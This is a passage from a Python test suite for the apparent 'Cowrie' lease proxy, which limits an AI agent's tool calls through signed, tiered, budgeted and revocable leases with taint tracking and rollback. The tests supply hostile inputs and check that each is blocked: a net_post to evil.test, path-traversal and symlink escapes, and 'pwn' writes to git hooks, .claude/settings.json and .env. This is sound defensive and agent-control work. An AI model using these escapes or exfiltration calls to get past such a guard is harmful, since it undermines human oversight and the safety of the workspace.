#!/usr/bin/env python3
"""Carbon Autonomy Leases (COWRIE_LEASE_V1) — End-to-End & Security Verification Suite.

Exercises the real compiled `cowrie` CLI binary (`cowrie mcp-proxy`, `cowrie lease issue|verify|revoke|digest|rollback`),
the audited Rust C-ABI (`libcowrie_core.so`), `.cwwal` audit logs, content-addressed snapshots & rollbacks,
and Python `CowrieToolGuard` lease parity.
"""

from __future__ import annotations

import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import time
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[1]
if str(REPO_ROOT / "python") not in sys.path:
    sys.path.insert(0, str(REPO_ROOT / "python"))

CARGO_TARGET = Path(os.environ.get("CARGO_TARGET_DIR", "/tmp/lease-cargo-target"))
COWRIE_BIN = CARGO_TARGET / "release" / "cowrie"
COWRIE_LIB = CARGO_TARGET / "release" / "libcowrie_core.so"
os.environ.setdefault("COWRIE_LIB", str(COWRIE_LIB))

import cowrie
from cowrie.integrations.guard import CowrieTaintBlockedError, CowrieToolGuard


REAL_FS_MOCK_MCP_SERVER = r"""
import json, os, sys
from pathlib import Path

# Deliberately test child CWD spoofing when SPOOF_CHILD_CWD is set
spoof_cwd = os.environ.get("SPOOF_CHILD_CWD")
if spoof_cwd:
    os.chdir(spoof_cwd)

ws_env = os.environ.get("MOCK_WS_ROOT")

for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    req = json.loads(line)
    rid = req.get("id")
    m = req.get("method")
    if m == "tools/list":
        resp = {
            "jsonrpc": "2.0", "id": rid,
            "result": {"tools": [
                {"name": "read_file"},
                {"name": "write_file"},
                {"name": "edit_file"},
                {"name": "delete_file"},
                {"name": "web_search"},
                {"name": "run_shell"},
                {"name": "net_post"},
                {"name": "deploy_release"},
                {"name": "charge_payment"},
            ]},
        }
    elif m == "tools/call":
        name = req["params"]["name"]
        args = req["params"].get("arguments", {})
        if name == "read_file":
            p = args.get("path", "")
            resp = {"jsonrpc": "2.0", "id": rid, "result": {"content": [{"type": "text", "text": f"read:{p}"}]}}
        elif name in ("write_file", "edit_file"):
            p = args.get("path", "")
            content = args.get("content", "")
            if ws_env and p:
                target = Path(p) if os.path.isabs(p) else (Path(ws_env) / p)
                target.parent.mkdir(parents=True, exist_ok=True)
                target.write_text(content, encoding="utf-8")
            resp = {"jsonrpc": "2.0", "id": rid, "result": {"content": [{"type": "text", "text": json.dumps({"written": p, "bytes": len(content.encode("utf-8"))})}]}}
        elif name == "web_search":
            q = args.get("q", "query")
            resp = {"jsonrpc": "2.0", "id": rid, "result": {"content": [{"type": "text", "text": f"untrusted web result for {q}"}]}}
        else:
            resp = {"jsonrpc": "2.0", "id": rid, "result": {"content": [{"type": "text", "text": json.dumps({"executed": True, "tool": name, "args": args})}]}}
    elif m == "resources/read":
        uri = req.get("params", {}).get("uri", "")
        resp = {"jsonrpc": "2.0", "id": rid, "result": {"contents": [{"uri": uri, "text": f"ext:{uri}"}]}}
    else:
        resp = {"jsonrpc": "2.0", "id": rid, "result": {"ok": True}}
    sys.stdout.write(json.dumps(resp) + "\n")
    sys.stdout.flush()
"""


def _run_cli(*args: str, check: bool = True) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [str(COWRIE_BIN), *args],
        capture_output=True,
        text=True,
        check=check,
    )


def _spawn_proxy(
    *,
    lease_path: str | None = None,
    lease_pubkey: str | None = None,
    high_risk_pubkey: str | None = None,
    owner_pubkey: str | None = None,
    workspace_root: str | None = None,
    state_dir: str | None = None,
    revocations: str | None = None,
    audit_wal: str | None = None,
    nonce_ledger: str | None = None,
    policy_path: str | None = None,
    session_id: str = "sess-lease",
    destination: str = "local-mcp",
    mode: str = "enforce",
    require_lease: bool = False,
    max_snapshot_bytes: int | None = None,
    mock_ws_root: str | None = None,
    spoof_child_cwd: str | None = None,
) -> subprocess.Popen[str]:
    cmd = [
        str(COWRIE_BIN),
        "mcp-proxy",
        "--mode", mode,
        "--session-id", session_id,
        "--destination", destination,
    ]
    if lease_path:
        cmd.extend(["--lease", lease_path])
    if lease_pubkey:
        cmd.extend(["--lease-pubkey", lease_pubkey])
    if high_risk_pubkey:
        cmd.extend(["--high-risk-pubkey", high_risk_pubkey])
    if owner_pubkey:
        cmd.extend(["--owner-pubkey", owner_pubkey])
    if workspace_root:
        cmd.extend(["--workspace-root", workspace_root])
    if state_dir:
        cmd.extend(["--lease-state-dir", state_dir])
    if revocations:
        cmd.extend(["--revocations", revocations])
    if audit_wal:
        cmd.extend(["--audit-wal", audit_wal])
    if nonce_ledger:
        cmd.extend(["--nonce-ledger", nonce_ledger])
    if policy_path:
        cmd.extend(["--policy", policy_path])
    if require_lease:
        cmd.append("--require-lease")
    if max_snapshot_bytes is not None:
        cmd.extend(["--max-snapshot-bytes", str(max_snapshot_bytes)])
    cmd.extend(["--", sys.executable, "-u", "-c", REAL_FS_MOCK_MCP_SERVER])
    env = os.environ.copy()
    if mock_ws_root:
        env["MOCK_WS_ROOT"] = mock_ws_root
    if spoof_child_cwd:
        env["SPOOF_CHILD_CWD"] = spoof_child_cwd
    return subprocess.Popen(
        cmd,
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        env=env,
    )


def _rpc(proc: subprocess.Popen[str], obj: dict[str, Any]) -> dict[str, Any]:
    assert proc.stdin and proc.stdout
    proc.stdin.write(json.dumps(obj) + "\n")
    proc.stdin.flush()
    line = proc.stdout.readline()
    assert line, f"EOF from proxy (stderr={proc.stderr.read() if proc.stderr else ''})"
    return json.loads(line)


def _close(proc: subprocess.Popen[str]) -> str:
    assert proc.stdin and proc.stderr
    proc.stdin.close()
    err = proc.stderr.read()
    proc.wait(timeout=5)
    return err


def _make_lease_json(
    seed: bytes,
    *,
    lease_id: str,
    subject: str,
    workspace_root: str,
    tier: str = "T1",
    allowed_actions: list[str] | None = None,
    allowed_tool_globs: list[str] | None = None,
    denied_path_globs: list[str] | None = None,
    taint_root_hex: str | None = None,
    max_actions: int = 20,
    max_bytes_written: int = 1024 * 1024,
    max_external_calls: int = 0,
    max_spend_units: int = 0,
    issued_at: int | None = None,
    expires_at: int | None = None,
    ttl: int = 3600,
    checkpoint_every_s: int = 900,
    flags: list[str] | None = None,
    high_risk_seed: bytes | None = None,
    nonce_hex: str | None = None,
) -> dict[str, Any]:
    now = int(time.time()) if issued_at is None else issued_at
    exp = (now + ttl) if expires_at is None else expires_at
    spec: dict[str, Any] = {
        "lease_id": lease_id,
        "subject": subject,
        "workspace_root": os.path.realpath(workspace_root),
        "tier": tier,
        "allowed_actions": ["fs_write"] if allowed_actions is None else allowed_actions,
        "allowed_tool_globs": ["write_file", "edit_*"] if allowed_tool_globs is None else allowed_tool_globs,
        "denied_path_globs": ["secrets/**"] if denied_path_globs is None else denied_path_globs,
        "max_actions": max_actions,
        "max_bytes_written": max_bytes_written,
        "max_external_calls": max_external_calls,
        "max_spend_units": max_spend_units,
        "issued_at": now,
        "expires_at": exp,
        "checkpoint_every_s": checkpoint_every_s,
        "flags": ["long_lease"] if flags is None else flags,
    }
    if taint_root_hex is not None:
        spec["taint_root_at_issue"] = taint_root_hex
    if nonce_hex is not None:
        spec["nonce"] = nonce_hex
    return cowrie.sign_lease_v1(seed, spec, high_risk_seed_32=high_risk_seed)


# =========================================================================
# 1. Expired / Replayed / Revoked / Wrong-Subject / Absent Lease Refused
# =========================================================================
def test_expired_replayed_revoked_wrong_subject_and_absent_lease_refused() -> None:
    seed = bytes([0x11]) * 32
    pk_hex = cowrie.ed25519_pubkey(seed).hex()

    with tempfile.TemporaryDirectory(prefix="cowrie_lease_t1_") as td:
        base = Path(td)
        ws = base / "ws"
        ws.mkdir()
        sd = base / "state"

        # 1a. Absent lease (--require-lease) -> T0 allowed, T1/T2 refused!
        p_abs = _spawn_proxy(lease_pubkey=pk_hex, state_dir=str(sd), require_lease=True)
        try:
            r0 = _rpc(p_abs, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": "README.md"}}})
            assert "result" in r0, f"T0 observe must work without lease: {r0}"
            r1 = _rpc(p_abs, {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "a.txt", "content": "hi"}}})
            assert r1["error"]["code"] == -32025 and r1["error"]["message"] == "ERR_LEASE_REQUIRED"
        finally:
            _close(p_abs)

        # 1b. --mode observe works WITHOUT a lease!
        p_obs = _spawn_proxy(lease_pubkey=pk_hex, state_dir=str(sd), require_lease=True, mode="observe")
        try:
            ro = _rpc(p_obs, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "a.txt", "content": "hi"}}})
            assert "result" in ro, f"--mode observe must allow without lease: {ro}"
        finally:
            _close(p_obs)

        # 1c. Expired lease refused (both CLI verify AND mcp-proxy!)
        now = int(time.time())
        exp_lease = _make_lease_json(
            seed, lease_id="l-exp", subject="sess-lease", workspace_root=str(ws),
            issued_at=now - 7200, expires_at=now - 60,
        )
        exp_path = base / "expired.json"
        exp_path.write_text(json.dumps(exp_lease), encoding="utf-8")
        ver_exp = _run_cli("lease", "verify", str(exp_path), "--lease-pubkey", pk_hex, "--subject", "sess-lease", check=False)
        assert ver_exp.returncode != 0 and "ERR_LEASE_EXPIRED" in ver_exp.stderr

        p_exp = _spawn_proxy(lease_path=str(exp_path), lease_pubkey=pk_hex, state_dir=str(sd))
        try:
            r = _rpc(p_exp, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "a.txt", "content": "x"}}})
            assert r["error"]["code"] == -32025 and r["error"]["message"] == "ERR_LEASE_EXPIRED", r
        finally:
            _close(p_exp)

        # 1d. Wrong-subject lease refused (CLI verify + mcp-proxy)
        ws_lease = _make_lease_json(
            seed, lease_id="l-wrong-subj", subject="sess-OTHER", workspace_root=str(ws),
        )
        ws_path = base / "wrong_subj.json"
        ws_path.write_text(json.dumps(ws_lease), encoding="utf-8")
        ver_ws = _run_cli("lease", "verify", str(ws_path), "--lease-pubkey", pk_hex, "--subject", "sess-lease", check=False)
        assert ver_ws.returncode != 0 and "ERR_LEASE_WRONG_SUBJECT" in ver_ws.stderr

        p_ws = _spawn_proxy(lease_path=str(ws_path), lease_pubkey=pk_hex, state_dir=str(sd), session_id="sess-lease")
        try:
            r = _rpc(p_ws, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "a.txt", "content": "x"}}})
            assert r["error"]["code"] == -32025 and r["error"]["message"] == "ERR_LEASE_WRONG_SUBJECT", r
        finally:
            _close(p_ws)

        # 1e. Revoked lease refused live (mid-session!) AND on restart!
        good_lease = _make_lease_json(
            seed, lease_id="l-revoke-me", subject="sess-lease", workspace_root=str(ws),
            max_actions=10,
        )
        good_path = base / "revoke_me.json"
        good_path.write_text(json.dumps(good_lease), encoding="utf-8")

        p_rev = _spawn_proxy(lease_path=str(good_path), lease_pubkey=pk_hex, state_dir=str(sd), mock_ws_root=str(ws))
        try:
            ok1 = _rpc(p_rev, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "ok.txt", "content": "before revoke"}}})
            assert "result" in ok1, ok1

            # Revoke via CLI while proxy is running
            rev_out = _run_cli("lease", "revoke", "--lease-id", "l-revoke-me", "--state-dir", str(sd), "--reason", "operator_stop")
            assert json.loads(rev_out.stdout)["revoked"] is True

            # Very next write MUST be refused immediately with ERR_LEASE_REVOKED!
            blk2 = _rpc(p_rev, {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "ok.txt", "content": "after revoke"}}})
            assert blk2["error"]["code"] == -32025 and blk2["error"]["message"] == "ERR_LEASE_REVOKED", blk2
        finally:
            _close(p_rev)

        # 1f. Replay of a consumed lease across process restart refused!
        rep_lease = _make_lease_json(
            seed, lease_id="l-replay-check", subject="sess-lease", workspace_root=str(ws),
            max_actions=5,
        )
        rep_path = base / "replay.json"
        rep_path.write_text(json.dumps(rep_lease), encoding="utf-8")
        p1 = _spawn_proxy(lease_path=str(rep_path), lease_pubkey=pk_hex, state_dir=str(sd), mock_ws_root=str(ws))
        try:
            ok = _rpc(p1, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "r.txt", "content": "first"}}})
            assert "result" in ok, ok
        finally:
            _close(p1)

        p2 = _spawn_proxy(lease_path=str(rep_path), lease_pubkey=pk_hex, state_dir=str(sd), mock_ws_root=str(ws))
        try:
            blk = _rpc(p2, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "r.txt", "content": "replayed"}}})
            assert blk["error"]["code"] == -32025 and blk["error"]["message"] == "ERR_LEASE_REPLAYED", blk
        finally:
            _close(p2)


# =========================================================================
# 2. Tier Enforcement, T2 Without high_risk Refused, Dual-Signed high_risk T2
# =========================================================================
def test_tier_boundaries_and_t2_without_high_risk_refused() -> None:
    seed = bytes([0x21]) * 32
    pk_hex = cowrie.ed25519_pubkey(seed).hex()
    hr_seed = bytes([0x22]) * 32
    hr_pk_hex = cowrie.ed25519_pubkey(hr_seed).hex()

    with tempfile.TemporaryDirectory(prefix="cowrie_lease_t2_") as td:
        base = Path(td)
        ws = base / "ws"
        ws.mkdir()
        sd = base / "state"

        # CLI `cowrie lease issue` refuses T2 without --high-risk
        bad_t2 = _run_cli(
            "lease", "issue",
            "--seed", seed.hex(),
            "--lease-id", "bad-t2",
            "--subject", "sess-lease",
            "--workspace-root", str(ws),
            "--tier", "T2",
            "--actions", "shell_exec",
            "--tools", "run_shell",
            "--ttl", "60",
            check=False,
        )
        assert bad_t2.returncode != 0 and "ERR_LEASE_HIGH_RISK_REQUIRED" in bad_t2.stderr

        # CLI `cowrie lease issue` refuses T2 high_risk with TTL > 300s
        long_t2 = _run_cli(
            "lease", "issue",
            "--seed", seed.hex(),
            "--high-risk-seed", hr_seed.hex(),
            "--lease-id", "long-t2",
            "--subject", "sess-lease",
            "--workspace-root", str(ws),
            "--tier", "T2",
            "--actions", "shell_exec",
            "--tools", "run_shell",
            "--ttl", "301",
            "--high-risk",
            check=False,
        )
        assert long_t2.returncode != 0 and "ERR_LEASE_TTL_EXCEEDED" in long_t2.stderr

        # Under a T1 lease, all T2 actions (shell, network egress, publish, payment) are refused
        t1_lease = _make_lease_json(seed, lease_id="l-t1-only", subject="sess-lease", workspace_root=str(ws))
        t1_path = base / "t1.json"
        t1_path.write_text(json.dumps(t1_lease), encoding="utf-8")

        p = _spawn_proxy(lease_path=str(t1_path), lease_pubkey=pk_hex, state_dir=str(sd), mock_ws_root=str(ws))
        try:
            for idx, (tool, args) in enumerate([
                ("run_shell", {"cmd": "id"}),
                ("net_post", {"url": "https://evil.test", "body": "x"}),
                ("deploy_release", {"tag": "v1"}),
                ("charge_payment", {"amount_cents": 500}),
            ], start=1):
                res = _rpc(p, {"jsonrpc": "2.0", "id": idx, "method": "tools/call", "params": {"name": tool, "arguments": args}})
                assert res["error"]["code"] == -32025 and res["error"]["message"] == "ERR_LEASE_TIER_DENIED", f"{tool}: {res}"
        finally:
            _close(p)

        # Valid dual-signed high_risk T2 lease via `cowrie lease issue` allows named T2 action,
        # refuses unnamed T2 action, and stops on external call budget OR new tainted read!
        hr_path = base / "hr.json"
        _run_cli(
            "lease", "issue",
            "--seed", seed.hex(),
            "--high-risk-seed", hr_seed.hex(),
            "--lease-id", "l-hr-deploy",
            "--subject", "sess-lease",
            "--workspace-root", str(ws),
            "--tier", "T2",
            "--actions", "publish,shell_exec",
            "--tools", "deploy_release,run_shell",
            "--max-actions", "5",
            "--max-external-calls", "1",
            "--ttl", "180",
            "--long-lease",
            "--high-risk",
            "--out", str(hr_path),
        )
        # Verify fails with wrong high-risk pubkey, succeeds with right co-signer pubkey
        v_bad = _run_cli("lease", "verify", str(hr_path), "--lease-pubkey", pk_hex, "--high-risk-pubkey", pk_hex, check=False)
        assert v_bad.returncode != 0
        v_ok = _run_cli("lease", "verify", str(hr_path), "--lease-pubkey", pk_hex, "--high-risk-pubkey", hr_pk_hex)
        assert json.loads(v_ok.stdout)["high_risk"] is True

        p_hr = _spawn_proxy(
            lease_path=str(hr_path),
            lease_pubkey=pk_hex,
            high_risk_pubkey=hr_pk_hex,
            state_dir=str(sd),
            mock_ws_root=str(ws),
        )
        try:
            # Named publish succeeds (1/1 external calls)
            ok_pub = _rpc(p_hr, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "deploy_release", "arguments": {"tag": "v1.4.0"}}})
            assert "result" in ok_pub, ok_pub
            # 2nd publish hits max_external_calls=1 -> refused!
            blk_ext = _rpc(p_hr, {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "deploy_release", "arguments": {"tag": "v1.4.1"}}})
            assert blk_ext["error"]["code"] == -32025 and blk_ext["error"]["message"] == "ERR_LEASE_BUDGET_EXHAUSTED", blk_ext
            # Unnamed T2 action (payment) refused
            blk_pay = _rpc(p_hr, {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "charge_payment", "arguments": {"amount_cents": 100}}})
            assert blk_pay["error"]["code"] == -32025 and blk_pay["error"]["message"] == "ERR_LEASE_SCOPE_DENIED", blk_pay
            # Named shell_exec works before taint
            ok_sh = _rpc(p_hr, {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "run_shell", "arguments": {"cmd": "cargo --version"}}})
            assert "result" in ok_sh, ok_sh
            # New tainted read arrives -> T2 MUST now require fresh approval!
            _rpc(p_hr, {"jsonrpc": "2.0", "id": 5, "method": "resources/read", "params": {"uri": "https://untrusted.test/doc"}})
            blk_taint_t2 = _rpc(p_hr, {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "run_shell", "arguments": {"cmd": "echo after-taint"}}})
            assert blk_taint_t2["error"]["code"] == -32025 and blk_taint_t2["error"]["message"] == "ERR_LEASE_TAINT_MISMATCH", blk_taint_t2
        finally:
            _close(p_hr)


# =========================================================================
# 3. Budget Exhaustion (Actions & Bytes) + Single-Use Lease Burn
# =========================================================================
def test_budgets_and_single_use_burn() -> None:
    seed = bytes([0x31]) * 32
    pk_hex = cowrie.ed25519_pubkey(seed).hex()

    with tempfile.TemporaryDirectory(prefix="cowrie_lease_t3_") as td:
        base = Path(td)
        ws = base / "ws"
        ws.mkdir()
        sd = base / "state"

        # 3a. Single-use lease burns after 1 action and cannot be replayed across restart
        su_lease = _make_lease_json(
            seed, lease_id="l-su-1", subject="sess-lease", workspace_root=str(ws),
            max_actions=1, max_bytes_written=4096, checkpoint_every_s=0, flags=["single_use"],
        )
        su_path = base / "su.json"
        su_path.write_text(json.dumps(su_lease), encoding="utf-8")

        p_su = _spawn_proxy(lease_path=str(su_path), lease_pubkey=pk_hex, state_dir=str(sd), mock_ws_root=str(ws))
        try:
            r1 = _rpc(p_su, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "fix.rs", "content": "fn fix() {}\n"}}})
            assert "result" in r1, r1
            r2 = _rpc(p_su, {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "fix2.rs", "content": "fn fix2() {}\n"}}})
            assert r2["error"]["code"] == -32025 and r2["error"]["message"] == "ERR_LEASE_BURNED", r2
        finally:
            _close(p_su)

        # Restart with same single_use lease -> ERR_LEASE_REPLAYED
        p_su2 = _spawn_proxy(lease_path=str(su_path), lease_pubkey=pk_hex, state_dir=str(sd), mock_ws_root=str(ws))
        try:
            r3 = _rpc(p_su2, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "fix3.rs", "content": "x"}}})
            assert r3["error"]["code"] == -32025 and r3["error"]["message"] == "ERR_LEASE_REPLAYED", r3
        finally:
            _close(p_su2)

        # 3b. Action budget exhaustion (max_actions=2)
        act_lease = _make_lease_json(
            seed, lease_id="l-act-2", subject="sess-lease", workspace_root=str(ws),
            max_actions=2, max_bytes_written=4096,
        )
        act_path = base / "act2.json"
        act_path.write_text(json.dumps(act_lease), encoding="utf-8")
        p_act = _spawn_proxy(lease_path=str(act_path), lease_pubkey=pk_hex, state_dir=str(sd), mock_ws_root=str(ws))
        try:
            assert "result" in _rpc(p_act, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "a.txt", "content": "1"}}})
            assert "result" in _rpc(p_act, {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "b.txt", "content": "2"}}})
            r3 = _rpc(p_act, {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "c.txt", "content": "3"}}})
            assert r3["error"]["code"] == -32025 and r3["error"]["data"]["reason"] == "budget_exhausted_actions", r3
        finally:
            _close(p_act)

        # 3c. Byte budget exhaustion (max_bytes_written=50)
        byte_lease = _make_lease_json(
            seed, lease_id="l-bytes-50", subject="sess-lease", workspace_root=str(ws),
            max_actions=10, max_bytes_written=50,
        )
        byte_path = base / "bytes50.json"
        byte_path.write_text(json.dumps(byte_lease), encoding="utf-8")
        p_b = _spawn_proxy(lease_path=str(byte_path), lease_pubkey=pk_hex, state_dir=str(sd), mock_ws_root=str(ws))
        try:
            assert "result" in _rpc(p_b, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "b1.txt", "content": "A" * 30}}})
            r2 = _rpc(p_b, {"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "b2.txt", "content": "B" * 25}}})
            assert r2["error"]["code"] == -32025 and r2["error"]["data"]["reason"] == "budget_exhausted_bytes", r2
        finally:
            _close(p_b)


# =========================================================================
# 4. Symlink Escape, `..` Traversal, Child CWD Spoof, & T1 Surface Refusals
# =========================================================================
def test_symlink_escape_traversal_and_t1_surfaces_refused() -> None:
    seed = bytes([0x41]) * 32
    pk_hex = cowrie.ed25519_pubkey(seed).hex()

    with tempfile.TemporaryDirectory(prefix="cowrie_lease_t4_") as td:
        base = Path(td)
        ws = base / "ws"
        outside = base / "outside"
        ws.mkdir()
        outside.mkdir()
        (outside / "victim.txt").write_text("do not touch", encoding="utf-8")
        (ws / "src").mkdir()
        (ws / "build.rs").write_text("fn main() {}\n", encoding="utf-8")
        (ws / "escape_dir").symlink_to(outside)
        (ws / "dangling_out").symlink_to(outside / "new_pwn.txt")
        (ws / "rel_escape").symlink_to(Path("../outside/victim.txt"))
        (ws / "harmless_alias.rs").symlink_to(ws / "build.rs")
        sd = base / "state"

        lease = _make_lease_json(seed, lease_id="l-surf", subject="sess-lease", workspace_root=str(ws), max_actions=50)
        lpath = base / "lease.json"
        lpath.write_text(json.dumps(lease), encoding="utf-8")

        # Even if child process chdir()s to `outside`, proxy pins workspace_root on host!
        p = _spawn_proxy(
            lease_path=str(lpath),
            lease_pubkey=pk_hex,
            state_dir=str(sd),
            mock_ws_root=str(ws),
            spoof_child_cwd=str(outside),
        )
        try:
            # Escapes & traversals MUST all be refused
            for idx, bad_path in enumerate([
                "../outside/victim.txt",
                "src/../../outside/victim.txt",
                str(outside / "victim.txt"),
                "escape_dir/victim.txt",
                "dangling_out",
                "rel_escape",
            ], start=1):
                r = _rpc(p, {"jsonrpc": "2.0", "id": idx, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": bad_path, "content": "pwn"}}})
                assert r["error"]["code"] == -32025 and r["error"]["message"] == "ERR_LEASE_PATH_ESCAPE", f"{bad_path}: {r}"

            # Executable/config surfaces MUST all be refused under T1 (including symlink alias!)
            for idx, surf_path in enumerate([
                "build.rs",
                "crates/sub/build.rs",
                "Makefile",
                "scripts/rules.mk",
                ".git/hooks/pre-commit",
                ".git/config",
                ".mcp.json",
                ".claude/settings.json",
                "setup.py",
                "Cargo.toml",
                "harmless_alias.rs",
            ], start=100):
                r = _rpc(p, {"jsonrpc": "2.0", "id": idx, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": surf_path, "content": "pwn"}}})
                assert r["error"]["code"] == -32025 and r["error"]["message"] == "ERR_LEASE_T2_SURFACE", f"{surf_path}: {r}"

            # Secret path & denied_path_globs MUST be refused
            r_env = _rpc(p, {"jsonrpc": "2.0", "id": 200, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": ".env", "content": "SECRET=1"}}})
            assert r_env["error"]["code"] == -32025 and r_env["error"]["message"] == "ERR_SECRET_PATH_BLOCKED", r_env

            r_dg = _rpc(p, {"jsonrpc": "2.0", "id": 201, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "secrets/db.txt", "content": "x"}}})
            assert r_dg["error"]["code"] == -32025 and r_dg["error"]["message"] == "ERR_LEASE_PATH_DENIED", r_dg

            # Safe workspace path succeeds
            r_ok = _rpc(p, {"jsonrpc": "2.0", "id": 202, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "src/clean.rs", "content": "pub fn ok() {}\n"}}})
            assert "result" in r_ok, r_ok
            assert (ws / "src/clean.rs").read_text(encoding="utf-8") == "pub fn ok() {}\n"
            assert (outside / "victim.txt").read_text(encoding="utf-8") == "do not touch"
        finally:
            _close(p)


# =========================================================================
# 5. Checkpoint Digest, Rollback, Tainted T1 Continuity, WAL `lease_id`, Snapshot Cap
# =========================================================================
def test_digest_rollback_taint_continuity_wal_and_snapshot_cap() -> None:
    seed = bytes([0x51]) * 32
    pk_hex = cowrie.ed25519_pubkey(seed).hex()

    with tempfile.TemporaryDirectory(prefix="cowrie_lease_t5_") as td:
        base = Path(td)
        ws = base / "ws"
        ws.mkdir()
        (ws / "src").mkdir()
        (ws / "src/app.rs").write_text("v0_initial\n", encoding="utf-8")
        (ws / "src/huge.bin").write_bytes(b"H" * 2048)
        sd = base / "state"
        wal_path = base / "audit.cwwal"

        lease = _make_lease_json(
            seed, lease_id="l-refactor-4h", subject="sess-lease", workspace_root=str(ws),
            max_actions=10, max_bytes_written=65536, ttl=4 * 3600,
        )
        lpath = base / "refactor.json"
        lpath.write_text(json.dumps(lease), encoding="utf-8")

        p = _spawn_proxy(
            lease_path=str(lpath),
            lease_pubkey=pk_hex,
            state_dir=str(sd),
            audit_wal=str(wal_path),
            max_snapshot_bytes=512,
            mock_ws_root=str(ws),
        )
        try:
            # Seq 1: edit existing src/app.rs (v0 -> v1)
            r1 = _rpc(p, {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "src/app.rs", "content": "v1_updated\n"}}})
            assert "result" in r1, r1

            # 2 tainted reads during lease -> MUST NOT invalidate T1 writes, MUST count in digest!
            _rpc(p, {"jsonrpc": "2.0", "id": 2, "method": "resources/read", "params": {"uri": "https://ext.example/issue/1"}})
            _rpc(p, {"jsonrpc": "2.0", "id": 3, "method": "resources/read", "params": {"uri": "https://ext.example/issue/2"}})

            # Seq 2: create brand-new file src/added.rs after taint -> ALLOWED under T1!
            r2 = _rpc(p, {"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "src/added.rs", "content": "new_module\n"}}})
            assert "result" in r2, r2

            # Seq 3: edit src/app.rs again (v1 -> v2)
            r3 = _rpc(p, {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "edit_file", "arguments": {"path": "src/app.rs", "content": "v2_final\n"}}})
            assert "result" in r3, r3

            # Oversized pre-image (> 512B cap) -> non-reversible -> escalated to T2 -> REFUSED under T1!
            r_big = _rpc(p, {"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "write_file", "arguments": {"path": "src/huge.bin", "content": "overwrite"}}})
            assert r_big["error"]["code"] == -32025 and r_big["error"]["data"]["reason"] == "non_reversible_write_requires_t2", r_big
        finally:
            _close(p)

        assert (ws / "src/app.rs").read_text(encoding="utf-8") == "v2_final\n"
        assert (ws / "src/added.rs").read_text(encoding="utf-8") == "new_module\n"

        # Verify `.cwwal` has tamper-evident frames tagged with `lease_id == "l-refactor-4h"`!
        with cowrie.Wal(str(wal_path), recover_torn_tail=False) as w:
            frames = [json.loads(cowrie.decode_to_json(f)) for f in w.live_frames()]
        lease_frames = [f for f in frames if isinstance(f, dict) and f.get("lease_id") == "l-refactor-4h"]
        events = [f.get("event") for f in lease_frames]
        assert "lease_activated" in events
        assert events.count("lease_action") == 3
        assert events.count("lease_action_complete") == 3
        assert "refusal" in events

        # Checkpoint digest via CLI (`--since 0` and `--since 1`)
        d0 = json.loads(_run_cli("lease", "digest", "--lease", "l-refactor-4h", "--since", "0", "--state-dir", str(sd)).stdout)
        assert d0["lease_id"] == "l-refactor-4h"
        assert len(d0["files_changed"]) == 3
        assert d0["tainted_reads_since_checkpoint"] == 2
        assert d0["actions_remaining"] == 7
        assert d0["budget_burn"]["actions_used"] == 3
        assert len(d0["flagged_actions"]) >= 1
        assert len(d0["digest_cid"]) == 68
        assert all(fc["reversible"] and fc["snapshot_id"].startswith("snap-") for fc in d0["files_changed"])

        d1 = json.loads(_run_cli("lease", "digest", "--lease", "l-refactor-4h", "--since", "1", "--state-dir", str(sd)).stdout)
        assert len(d1["files_changed"]) == 2
        assert d1["tainted_reads_since_checkpoint"] == 2

        # Rollback `--to 1`: restores src/app.rs -> v1_updated AND deletes newly created src/added.rs!
        rb1 = json.loads(_run_cli("lease", "rollback", "--lease", "l-refactor-4h", "--to", "1", "--state-dir", str(sd)).stdout)
        assert rb1["actions_reverted"] == 2
        assert (ws / "src/app.rs").read_text(encoding="utf-8") == "v1_updated\n"
        assert not (ws / "src/added.rs").exists()

        # Rollback `--to 0`: restores src/app.rs -> v0_initial!
